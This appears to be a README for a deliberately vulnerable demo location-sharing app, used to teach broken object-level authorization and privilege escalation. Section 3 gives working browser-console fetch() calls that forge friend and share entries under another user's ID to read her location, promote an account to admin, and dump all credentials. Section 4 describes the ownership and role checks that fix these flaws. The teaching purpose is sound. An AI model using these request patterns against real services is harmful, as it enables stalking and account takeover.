# GeoTrace & IDOR/BOLA & privilege escalation demo

- **`main`** vulnerable build, for showing the attacks
- **`fixed`** same app, with ownership checks added, for showing the fix

## 1. Project Setup

In the terminal, run:
```
npm install
npm run seed
npm run dev
```
This will create the localhost site on port 3000.

## 1.1. Seed Database

| table             | what a row means |
|-------------------|------------------|
| `users`           | one account: `id SERIAL`, username, password, display name, role, last lat/lng, `location_on` |
| `friendships`     | `(owner_id, friend_id)`: friend_id is on owner_id's friend list |
| `location_shares` | `(owner_id, viewer_id)`: owner_id shares live location with viewer_id |

- user ids are serial on purpose, so the IDOR is easy to show. The serial ID is not the bug, but the lack of ownership checking, which is what the `fixed` branch changes.

Demo accounts (seeded by `npm run seed`):

| username | password | role  | note |
|----------|----------|-------|------|
| alice    | alicepw  | user  | victim |
| bob      | bobpw    | user  | attacker |
| carol    | carolpw  | user  | bystander |
| root     | rootpw   | admin | the role Bob will escalate into |

# 2. Security Problem
## 2.1. How the app is supposed to work
1. log in with your regular account
2. search for friends and add them
3. your profile lists your friends and lets you toggle whether you want to share your live location with them. The "Start sharing" button will ask permission to access your location to stream your coordinates over a Socket.IO room called `location-[your ID]`.
4. If a friend shares their location with you, on their page you'll see a "View live location" button that will fetch their last known position and joins their Socket.IO room for live updates on a Leaflet map


Each one of these actions is implemented as a normal API call that takes the user's ID from the URL path or request body (like `POST /api/users/:id/friends`, or `POST /api/users:id/share`). On the `main` branch, two of those routes check that someone is logged in, but doesn't check if the ID in the URL matches the ID of the current session's user who is making that call. So it's missing that user comparison, which is why it can be exploited.

The attack happens at those two write endpoints (`/friends` and `/share`), where it doesn't stop an attacker from forging both of those calls using someone else's ID.

# 3. Attacks
## 3.1. Horizontal attack
On a regular window, login as Alice. On an incognito, log in as Bob.

Paste in Bob's console:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: `{error: "This user has not shared their location with you"}`

Still in Bob's console: (notice the `1` in the URL is Alkice's ID, not Bob's)
```
fetch('/api/users/1/friends', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ friendId: 2 })
}).then(r => r.json()).then(console.log)
```
Expect: Alice’s full record back, now showing `"friends":[2]`

Check that it's still not enough on its own:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: still the "not shared" error

Force the share-toggle:
```
fetch('/api/users/1/share', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ friendId: 2, share: true })
}).then(r => r.json()).then(console.log)
```
Expect: Alice’s record now showing `"sharingWith":[2]`

Read Alice's location:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: `{lat: ..., lng: ..., locationOn: false}`

## 3.2. Vertical attack

Change Bob's role to admin
```
fetch('/api/users/2', {
  method: 'PATCH',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ role: 'admin' })
}).then(r => r.json()).then(console.log)
```

Verify he can see everyone's credentials:
```
fetch('/api/admin/users?admin=true', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```

# 4. Defense
The fix is this function:
```
function requireSelf(req, res, next) {
  if (Number(req.params.id) !== req.session.userId) {
    return res.status(403).json({ error: 'You can only do this for your own account' });
  }
  next();
}
```
The issue before is that every route implicitly trusts the ID of the request as the identity of the current session's user instead of actually checking it against the current session user ID to see who it actually is.


## 4.1. Route by Route
### 4.1.1. `GET /api/users/:id`  
No `requireSelf` middleware (you need to look at other people's public profiles), but it manually branches: 

`if (Number(req.params.id) === req.session.userId) return res.json(u);`

Returns the full private record only to the owner. Everyone else gets `publicUser(u)` (id/username/displayName only, no friends/sharingWith/role/coords). This kills the BOLA where any logged-in user could pull anyone's full record.

### `GET /api/users/:id/location`
Adds `canViewLocation(owner, viewerId)`, which requires both `owner.friends.includes(viewerId)` and `owner.sharingWith.includes(viewerId)`. Checking `sharingWith` alone wouldn't be enough since the two lists aren't referentially linked.

### `POST /api/users/:id/friends`
Now has `requireSelf` in its chain, so you can only push an entry onto your own friends list. This closes the "add myself to the victim's friends list" BOLA.

### `POST /api/users/:id/share`
Also gets `requireSelf`, and a new check `if (!owner.friends.includes(Number(friendId))) return res.status(400)`, so even the owner can't share with someone who isn't already a friend — closes the "force Alice to share with Bob" exploit.

### `GET /api/admin/users`
Swaps the client-controlled `req.query.admin !== 'true'` check for `requireRole('admin')`, which looks up the session's actual stored role server-side via db.`getUserById(req.session.userId)`.

### Socket.IO `join-location`
Adds the session lookup (`io.engine.use(sessionMiddleware) + socket.request.session`) and the same `canViewLocation` check before `socket.join(...)`. In the vulnerable build this check doesn't exist at all on the join handler, so the fix is adding that check.